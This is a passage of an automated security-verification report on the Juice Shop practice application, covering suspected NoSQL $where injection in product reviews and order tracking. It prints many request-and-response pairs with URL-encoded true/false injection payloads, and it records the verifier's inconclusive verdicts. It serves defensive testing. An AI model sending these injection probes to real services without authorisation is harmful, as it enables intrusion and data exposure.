| **11** | `GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D633187%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D627198%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D633187%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 200, 30 bytes |
| **17** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D629681%29/reviews` | anonymous | 200, 30 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D632609%29/reviews` | anonymous | 200, 30 bytes |
| **20** | `GET /rest/products/1%20%26%26%20%28632609%21%3D%3D629681%29/reviews` | anonymous | 200, 30 bytes |
| … | 6 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-7b8553ee5cdc0879-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 4** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"93pRek6TrrBy3f8RW","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"kuW4knDbdujztFTyH","liked":true}]}
```

**Normal request · step 9** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"93pRek6TrrBy3f8RW","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"kuW4knDbdujztFTyH","liked":true}]}
```

**Normal request · step 17** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"93pRek6TrrBy3f8RW","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"kuW4knDbdujztFTyH","liked":true}]}
```

**Normal request · step 22** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"93pRek6TrrBy3f8RW","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"kuW4knDbdujztFTyH","liked":true}]}
```

**Attack · step 18** (true condition) · `GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D629681%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition in step 19: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D629681%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 19** (false condition) · `GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D632609%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 4: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D632609%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 20** (true condition, second form) · `GET /rest/products/1%20%26%26%20%28632609%21%3D%3D629681%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition, second form in step 21: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%20%26%26%20%28632609%21%3D%3D629681%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 21** (false condition, second form) · `GET /rest/products/1%20%26%26%20%28632609%21%3D%3D632609%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 4: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28632609%21%3D%3D632609%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 23** (true condition) · `GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D629681%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition in step 24: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D629681%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 24** (false condition) · `GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D632609%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 4: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28629681%3D%3D%3D632609%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 25** (true condition, second form) · `GET /rest/products/1%20%26%26%20%28632609%21%3D%3D629681%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition, second form in step 26: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%20%26%26%20%28632609%21%3D%3D629681%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 26** (false condition, second form) · `GET /rest/products/1%20%26%26%20%28632609%21%3D%3D632609%29/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 4: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%20%26%26%20%28632609%21%3D%3D632609%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 5** · `GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D627198%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D627198%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 6** · `GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D633187%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D633187%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 7** · `GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D627198%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D627198%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 8** · `GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D633187%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D633187%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 10** · `GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D627198%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D627198%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 11** · `GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D633187%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28627198%3D%3D%3D633187%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 12** · `GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D627198%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D627198%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 13** · `GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D633187%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%27%20%26%26%20%28633187%21%3D%3D633187%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 21 HTTP responses, including responses to true and false conditions.
- **Result** — the true predicates produced an empty observation; choose a signal present when the condition holds.
- **Verdict** — 🟢 **Not verified: not reproduced.** Flagged at routes/showProductReviews.ts:36, CWE-943.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 200, 30 B

the agent said: "id is concatenated unquoted into a $where JS numeric predicate; injecting an unquoted boolean predicate changes whether reviews for product 1 are returned"

experiment check: the true predicates produced an empty observation; choose a signal present when the condition holds
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-041-7b8553ee5cdc0879-exchanges.json`, `evidence/T-041-7b8553ee5cdc0879-poc.har`, `evidence/T-041-7b8553ee5cdc0879-nosql-where-injection-in-product-reviews-http-1.png`

<a id="t-042"></a>
#### 🟨 T-042 · NoSQL where injection in order tracking — routes/trackOrder.ts:18

**Undecided** · confidence low · 🟠 High, unchanged

**Review** Technical QA needs attention

**Limits:** 2 of 2 variants tested. The evidence does not establish a conclusive result for this finding.

[test details](#details-t-042)

##### 🟨 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-19 19:51 UTC | [F-042](../assessment/appsec-assessment-juice-shop-standard.html#t-042) |

**Why not confirmed:** No proof: the test ran, but the complementary true predicates did not produce the same observation.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /rest/track-order/1` | anonymous | 200, 45 bytes |
| **6** | `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D874056%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **7** | `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D877607%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **8** | `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D874056%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **9** | `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D877607%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **10** | `GET /rest/track-order/1` | anonymous | 200, 45 bytes |
| **11** | `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D874056%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **12** | `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D877607%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **13** | `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D874056%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **14** | `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D877607%29%20%26%26%20%27vrf316f9b…` | anonymous | 200, 79 bytes |
| **21** | `GET /rest/track-order/1` | anonymous | 200, 45 bytes |
| **22** | `GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D198596%29` | anonymous | 200, 57 bytes |
| **23** | `GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D203191%29` | anonymous | 200, 57 bytes |
| **24** | `GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D198596%29` | anonymous | 200, 57 bytes |
| **25** | `GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D203191%29` | anonymous | 200, 57 bytes |
| … | 5 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-042-75050eb841688ab7-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 5** (baseline input) · `GET /rest/track-order/1` as anonymous → 200, 45 bytes

```http
GET /rest/track-order/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1"}]}
```

**Normal request · step 10** (baseline input) · `GET /rest/track-order/1` as anonymous → 200, 45 bytes

```http
GET /rest/track-order/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1"}]}
```

**Normal request · step 21** (baseline input) · `GET /rest/track-order/1` as anonymous → 200, 45 bytes

```http
GET /rest/track-order/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1"}]}
```

**Normal request · step 26** (baseline input) · `GET /rest/track-order/1` as anonymous → 200, 45 bytes

```http
GET /rest/track-order/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1"}]}
```

**Attack · step 22** (true condition) · `GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D198596%29` as anonymous → 200, 57 bytes

```text
Compared with the false condition in step 23: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition's answer; the proof does not count this difference: the complementary true predicates did not produce the same observation.
```

```http
GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D198596%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1198596198596"}]}
```

**Attack · step 23** (false condition) · `GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D203191%29` as anonymous → 200, 57 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D203191%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1198596203191"}]}
```

**Attack · step 24** (true condition, second form) · `GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D198596%29` as anonymous → 200, 57 bytes

```text
Compared with the false condition, second form in step 25: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition, second form's answer; the proof does not count this difference: the complementary true predicates did not produce the same observation.
```

```http
GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D198596%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1203191198596"}]}
```

**Attack · step 25** (false condition, second form) · `GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D203191%29` as anonymous → 200, 57 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D203191%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1203191203191"}]}
```

**Attack · step 27** (true condition) · `GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D198596%29` as anonymous → 200, 57 bytes

```text
Compared with the false condition in step 28: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition's answer; the proof does not count this difference: the complementary true predicates did not produce the same observation.
```

```http
GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D198596%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1198596198596"}]}
```

**Attack · step 28** (false condition) · `GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D203191%29` as anonymous → 200, 57 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/1%20%26%26%20%28198596%3D%3D%3D203191%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1198596203191"}]}
```

**Attack · step 29** (true condition, second form) · `GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D198596%29` as anonymous → 200, 57 bytes

```text
Compared with the false condition, second form in step 30: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the false condition, second form's answer; the proof does not count this difference: the complementary true predicates did not produce the same observation.
```

```http
GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D198596%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1203191198596"}]}
```

**Attack · step 30** (false condition, second form) · `GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D203191%29` as anonymous → 200, 57 bytes

```text
Compared with the normal request in step 5: same status 200; /data has 1 entry there and 1 entry here, 1 of them not in the normal answer.
```

```http
GET /rest/track-order/1%20%26%26%20%28203191%21%3D%3D203191%29 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1203191203191"}]}
```

**Step 6** · `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D874056%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D874056%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1874056874056vrf316f9beavrf316f9bea"}]}
```

**Step 7** · `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D877607%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D877607%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1874056877607vrf316f9beavrf316f9bea"}]}
```

**Step 8** · `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D874056%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D874056%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1877607874056vrf316f9beavrf316f9bea"}]}
```

**Step 9** · `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D877607%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D877607%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1877607877607vrf316f9beavrf316f9bea"}]}
```

**Step 11** · `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D874056%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D874056%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1874056874056vrf316f9beavrf316f9bea"}]}
```

**Step 12** · `GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D877607%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28874056%3D%3D%3D877607%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1874056877607vrf316f9beavrf316f9bea"}]}
```

**Step 13** · `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D874056%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D874056%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1877607874056vrf316f9beavrf316f9bea"}]}
```

**Step 14** · `GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D877607%29%20%26%26%20%27vrf316f9b…` as anonymous → 200, 79 bytes

```http
GET /rest/track-order/1%27%20%26%26%20%28877607%21%3D%3D877607%29%20%26%26%20%27vrf316f9bea%27%3D%3D%27vrf316f9bea HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"1877607877607vrf316f9beavrf316f9bea"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 20 HTTP responses, including responses to true and false conditions.
- **Result** — the complementary true predicates did not produce the same observation.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the complementary true predicates did not produce the same observation.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   1 && {{predicate}}
Responses  baseline 200, 45 B; crafted 200, 79 B · 200, 57 B

the agent said: "Testing a second declared context: an unquoted numeric predicate (no apostrophes) spliced into the id, to check whether operator/space stripping also neutralizes injection without quote-breaking."

experiment check: the complementary true predicates did not produce the same observation
verdict not accepted: the true and false controls answer differently, so this is no negative result (experiment of step 4)  (plain: the true and false controls answered differently, so this is not a clean negative result either)
verdict not accepted: step 1 is not an answered request; cite only the experiments' requests (steps 5-14)  (plain: a re-read of earlier answers is not a new request; the proof may cite only the requests the test actually sent)
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-042-75050eb841688ab7-poc.har`, `evidence/T-042-75050eb841688ab7-nosql-where-injection-in-order-tracking-http-1.png`

##### 🟨 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-19 19:54 UTC | [F-042](../assessment/appsec-assessment-juice-shop-standard.html#t-042) |

**Why not confirmed:** No proof: the test ran, but the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/track-order/1'%20\|\|%20'1'=='1` | anonymous | 200, 47 bytes |
| **6** | `GET /rest/track-order/nonexistentorderzzz` | anonymous | 200, 63 bytes |
| **7** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D187648%29%20%26…` | anonymous | 200, 77 bytes |
| **8** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D189171%29%20%26…` | anonymous | 200, 77 bytes |
| **9** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D187648%29%20%26…` | anonymous | 200, 77 bytes |
| **10** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D189171%29%20%26…` | anonymous | 200, 77 bytes |
| **11** | `GET /rest/track-order/nonexistentorderzzz` | anonymous | 200, 63 bytes |
| **12** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D187648%29%20%26…` | anonymous | 200, 77 bytes |
| **13** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D189171%29%20%26…` | anonymous | 200, 77 bytes |
| **14** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D187648%29%20%26…` | anonymous | 200, 77 bytes |
| **15** | `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D189171%29%20%26…` | anonymous | 200, 77 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-042-b7fb03203a263c7b-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 6** (baseline input) · `GET /rest/track-order/nonexistentorderzzz` as anonymous → 200, 63 bytes

```http
GET /rest/track-order/nonexistentorderzzz HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz"}]}
```

**Normal request · step 11** (baseline input) · `GET /rest/track-order/nonexistentorderzzz` as anonymous → 200, 63 bytes

```http
GET /rest/track-order/nonexistentorderzzz HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz"}]}
```

**Attack · step 7** (true condition) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D187648%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the false condition in step 8: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz187648189171xx" → "nonexistentorderzzz187648187648xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D187648%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz187648187648xx"}]}
```

**Attack · step 8** (false condition) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D189171%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the normal request in step 6: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz" → "nonexistentorderzzz187648189171xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D189171%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz187648189171xx"}]}
```

**Attack · step 9** (true condition, second form) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D187648%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the false condition, second form in step 10: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz189171189171xx" → "nonexistentorderzzz189171187648xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D187648%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz189171187648xx"}]}
```

**Attack · step 10** (false condition, second form) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D189171%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the normal request in step 6: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz" → "nonexistentorderzzz189171189171xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28189171%21%3D%3D189171%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"nonexistentorderzzz189171189171xx"}]}
```

**Attack · step 12** (true condition) · `GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D187648%29%20%26…` as anonymous → 200, 77 bytes

```text
Compared with the false condition in step 13: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "nonexistentorderzzz187648189171xx" → "nonexistentorderzzz187648187648xx".
```

```http
GET /rest/track-order/nonexistentorderzzz%27%20%26%26%20%28187648%3D%3D%3D187648%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

